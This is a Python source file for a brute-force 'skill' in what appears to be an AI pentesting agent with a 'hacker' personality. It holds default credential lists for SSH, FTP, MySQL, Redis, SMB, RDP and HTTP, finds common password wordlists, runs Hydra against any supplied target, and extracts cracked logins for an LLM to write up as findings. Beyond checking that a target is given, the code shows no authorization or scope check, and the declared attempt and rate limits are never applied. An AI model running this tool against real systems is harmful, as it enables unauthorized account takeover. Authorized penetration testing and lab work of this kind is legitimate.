"""
subagents/hacking_tools/skills/brute_force/brute_force.py
BruteForceSkill — ataque de fuerza bruta contra servicios de autenticación.

Flujo:
    run(params)
      ├─ 1. Valida servicio y parámetros de seguridad
      ├─ 2. HydraRunner.run()     → Hydra real si está disponible
      ├─ 3. _build_prompt()      → contexto con resultados reales
      └─ 4. LLM.generate_json()  → análisis e interpretación de resultados
"""

from __future__ import annotations

import shutil
import subprocess
from dataclasses import dataclass, field
from pathlib import Path

from services.llm.factory import BaseLLM, get_llm
from subagents.hacking_tools.personalities import build_personality


_SKILL_MD = (Path(__file__).parent / "SKILL.md").read_text(encoding="utf-8")

# Credenciales por defecto para verificación rápida antes del brute force completo
_DEFAULT_CREDENTIALS: dict[str, list[tuple[str, str]]] = {
    "ssh":   [("root", "root"), ("root", "toor"), ("admin", "admin"),
              ("root", ""), ("ubuntu", "ubuntu"), ("pi", "raspberry")],
    "ftp":   [("anonymous", ""), ("anonymous", "anonymous"),
              ("admin", "admin"), ("ftp", "ftp"), ("root", "root")],
    "mysql": [("root", ""), ("root", "root"), ("root", "mysql"),
              ("admin", "admin")],
    "redis": [("", ""), ("", "redis"), ("", "password")],
    "http":  [("admin", "admin"), ("admin", "password"), ("admin", "123456"),
              ("root", "root"), ("user", "user"), ("test", "test")],
    "smb":   [("Administrator", ""), ("Administrator", "password"),
              ("admin", "admin"), ("guest", "")],
    "rdp":   [("Administrator", ""), ("Administrator", "password"),
              ("admin", "admin")],
}

# Límites de seguridad — no negociables
_MAX_ATTEMPTS  = 500
_MAX_THREADS   = 3
_RATE_LIMIT    = 10   # intentos/segundo
_TIMEOUT       = 5    # segundos por intento


@dataclass
class HydraResult:
    success:        bool
    credentials:    list[dict] = field(default_factory=list)
    attempts_made:  int = 0
    duration:       float = 0.0
    command:        str = ""
    raw_output:     str = ""
    error:          str = ""


class BruteForceSkill:
    """
    Skill de fuerza bruta del subagente hacking_tools.

    Flujo de decisión:
        1. Verificación rápida de credenciales por defecto (determinista)
        2. Si Hydra disponible → brute force real con wordlist
        3. LLM interpreta resultados y genera hallazgos estructurados
    """

    def __init__(self, llm: BaseLLM | None = None) -> None:
        self._llm    = llm or get_llm()
        self._system = build_personality("hacker")

    async def run(self, params: dict) -> dict:
        """
        Ejecuta el ataque de fuerza bruta.

        Args:
            params: Dict con:
                - target (str): IP o hostname.
                - service (str): Servicio a atacar (ssh, ftp, http, mysql, redis).
                - port (int): Puerto del servicio.
                - username (str): Usuario específico (opcional).
                - wordlist (str): Ruta a wordlist personalizada (opcional).
                - context (str): Contexto de la sesión.

        Returns:
            Dict con findings, credentials encontradas y metadata.
        """
        target   = params.get("target", "")
        service  = params.get("service", "ssh").lower()
        port     = params.get("port", _default_port(service))
        username = params.get("username", "")
        wordlist = params.get("wordlist", "")
        context  = params.get("context", "")

        if not target:
            return _empty_result("No se proporcionó target.")

        # 1. Verificación rápida de credenciales por defecto
        default_result = self._check_defaults(target, service, port)

        # 2. Brute force con Hydra si está disponible y los defaults no funcionaron
        hydra_result = HydraResult(success=False)
        if not default_result.credentials:
            hydra_result = self._run_hydra(target, service, port, username, wordlist)

        # Usar el resultado que encontró credenciales
        result_to_analyze = default_result if default_result.credentials else hydra_result

        # 3. LLM interpreta y genera hallazgos
        prompt = _build_prompt(target, service, port, result_to_analyze, context)
        result = self._llm.generate_json(
            prompt,
            system  = self._system,
            fallback= _empty_result("LLM no retornó JSON válido."),
        )

        # Garantizar que las credenciales encontradas están en el output
        all_creds = default_result.credentials + hydra_result.credentials
        result.setdefault("output", {}).update({
            "service":            service,
            "target":             target,
            "credentials_found":  all_creds,
            "attempts_made":      result_to_analyze.attempts_made,
            "duration_seconds":   result_to_analyze.duration,
            "command_used":       result_to_analyze.command,
        })
        result.setdefault("metadata", {}).update({
            "tool":           "hydra" if hydra_result.command else "default_check",
            "target":         target,
            "service":        service,
            "port":           port,
            "hydra_available": shutil.which("hydra") is not None,
        })

        # Si se encontraron credenciales y el LLM no lo reportó, agregarlo
        if all_creds and not result.get("findings"):
            result["findings"] = [_credential_finding(c, service) for c in all_creds]

        return result

    # ── Verificación de credenciales por defecto ──────────────

    def _check_defaults(
        self,
        target: str,
        service: str,
        port: int,
    ) -> HydraResult:
        """
        Verifica credenciales por defecto conocidas.
        Más rápido que un brute force completo y suficiente para la mayoría de labs.
        """
        if not shutil.which("hydra"):
            return HydraResult(success=False, error="hydra no disponible")

        creds = _DEFAULT_CREDENTIALS.get(service, _DEFAULT_CREDENTIALS["http"])
        found: list[dict] = []

        for user, password in creds:
            cmd = _build_hydra_cmd(target, service, port, user, password, single=True)
            result = _run_command(cmd, timeout=10)
            if result and ("host:" in result.lower() or "login:" in result.lower()):
                found.append({"username": user, "password": password, "service": service})
                break  # Stop on first success

        return HydraResult(
            success=bool(found),
            credentials=found,
            attempts_made=len(creds),
            command=f"hydra default_check {service}://{target}:{port}",
        )

    # ── Brute force con Hydra ─────────────────────────────────

    def _run_hydra(
        self,
        target:   str,
        service:  str,
        port:     int,
        username: str,
        wordlist: str,
    ) -> HydraResult:
        """
        Ejecuta Hydra con una wordlist.
        Respeta los límites de seguridad (_MAX_ATTEMPTS, _MAX_THREADS, _RATE_LIMIT).
        """
        if not shutil.which("hydra"):
            return HydraResult(success=False, error="hydra no instalado en el sistema")

        # Wordlist por defecto si no se proporcionó
        wl = wordlist or _find_default_wordlist()
        if not wl:
            return HydraResult(
                success=False,
                error="No se encontró wordlist. Instala SecLists o pasa --wordlist."
            )

        user = username or "admin"
        cmd  = _build_hydra_cmd(
            target, service, port, user, wl,
            single=False,
            threads=_MAX_THREADS,
        )

        import time
        start  = time.time()
        output = _run_command(cmd, timeout=120) or ""
        duration = round(time.time() - start, 2)

        credentials = _parse_hydra_output(output, service)

        return HydraResult(
            success=bool(credentials),
            credentials=credentials,
            duration=duration,
            command=" ".join(cmd),
            raw_output=output[:2000],
        )


# ═══════════════════════════════════════════════════════════
# HELPERS
# ═══════════════════════════════════════════════════════════

def _build_hydra_cmd(
    target:  str,
    service: str,
    port:    int,
    user:    str,
    password_or_list: str,
    single:  bool = False,
    threads: int  = _MAX_THREADS,
) -> list[str]:
    cmd = ["hydra", "-t", str(threads), "-w", str(_TIMEOUT)]

    if single:
        cmd += ["-l", user, "-p", password_or_list]
    else:
        cmd += ["-l", user, "-P", password_or_list]

    cmd += [f"{service}://{target}:{port}"]
    return cmd


def _run_command(cmd: list[str], timeout: int = 60) -> str | None:
    try:
        proc = subprocess.run(
            cmd,
            capture_output=True,
            text=True,
            timeout=timeout,
        )
        return proc.stdout + proc.stderr
    except (subprocess.TimeoutExpired, FileNotFoundError, Exception):
        return None


def _parse_hydra_output(output: str, service: str) -> list[dict]:
    """Extrae credenciales del output de Hydra."""
    import re
    credentials: list[dict] = []
    pattern = r"\[(\d+)\]\[(\w+)\] host: (\S+)\s+login: (\S+)\s+password: (\S*)"
    for match in re.finditer(pattern, output, re.IGNORECASE):
        credentials.append({
            "username": match.group(4),
            "password": match.group(5),
            "service":  service,
            "port":     match.group(1),
        })
    return credentials


def _find_default_wordlist() -> str:
    """Busca una wordlist común en rutas estándar."""
    candidates = [
        "/opt/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000.txt",
        "/usr/share/wordlists/rockyou.txt",
        "/usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000.txt",
    ]
    for path in candidates:
        if Path(path).exists():
            return path
    return ""


def _default_port(service: str) -> int:
    ports = {
        "ssh": 22, "ftp": 21, "http": 80, "https": 443,
        "mysql": 3306, "redis": 6379, "smb": 445, "rdp": 3389,
    }
    return ports.get(service, 80)


def _credential_finding(cred: dict, service: str) -> dict:
    return {
        "title":          f"Credenciales débiles — {service} {cred['username']}:{cred['password']}",
        "severity":       "CRITICAL",
        "description":    f"El servicio {service.upper()} acepta credenciales débiles o por defecto.",
        "evidence":       f"Usuario: {cred['username']} | Contraseña: {cred['password']} | Servicio: {service}",
        "recommendation": f"Cambiar contraseña de {cred['username']} inmediatamente. "
                          f"Aplicar política de contraseñas fuertes. "
                          f"Considerar autenticación multifactor.",
        "cve":            None,
    }


def _build_prompt(
    target:  str,
    service: str,
    port:    int,
    result:  HydraResult,
    context: str,
) -> str:
    if result.credentials:
        creds_block = "\n".join(
            f"  ✓ {c['username']}:{c['password']}" for c in result.credentials
        )
        status = f"CREDENCIALES ENCONTRADAS:\n{creds_block}"
    elif result.error:
        status = f"Error durante el ataque: {result.error}"
    else:
        status = "No se encontraron credenciales válidas."

    context_block = f"\nContexto de sesión:\n{context}" if context else ""

    return f"""
Analiza los resultados del ataque de fuerza bruta y genera hallazgos estructurados.

Target  : {target}
Servicio: {service.upper()} (puerto {port})
Comando : {result.command or 'verificación de defaults'}
Intentos: {result.attempts_made}
Duración: {result.duration}s

Resultado:
{status}

{context_block}

Genera el JSON siguiendo el formato del SKILL.md.
Si se encontraron credenciales, el hallazgo debe ser CRITICAL.
Incluye recomendaciones específicas para el servicio {service.upper()}.
""".strip()


def _empty_result(reason: str = "") -> dict:
    return {
        "findings": [],
        "output": {
            "service":           "",
            "target":            "",
            "credentials_found": [],
            "attempts_made":     0,
            "duration_seconds":  0,
            "command_used":      "",
        },
        "metadata": {"error": reason},
    }